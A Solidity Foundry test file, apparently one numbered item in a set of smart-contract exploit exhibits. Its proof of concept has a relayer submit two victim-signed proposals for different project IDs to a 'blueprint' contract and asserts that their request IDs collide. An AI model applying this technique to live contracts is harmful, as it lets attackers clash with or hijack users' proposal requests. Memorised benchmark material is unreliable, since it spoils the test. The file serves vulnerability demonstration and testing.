// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L05_r2 is ExhibitHarness {
    function _signProposal(uint256 pk, bytes32 pid, string memory rec, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);

        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        string memory rec = "same-rec-param";
        string memory url = "https://example.com";

        bytes memory sig1 = _signProposal(pk, pid1, rec, url);
        bytes memory sig2 = _signProposal(pk, pid2, rec, url);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid1, rec, url, sig1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pid2, rec, url, sig2);
        vm.stopPrank();

        assertEq(req1, req2, "proposal request IDs did not collide");
    }
}
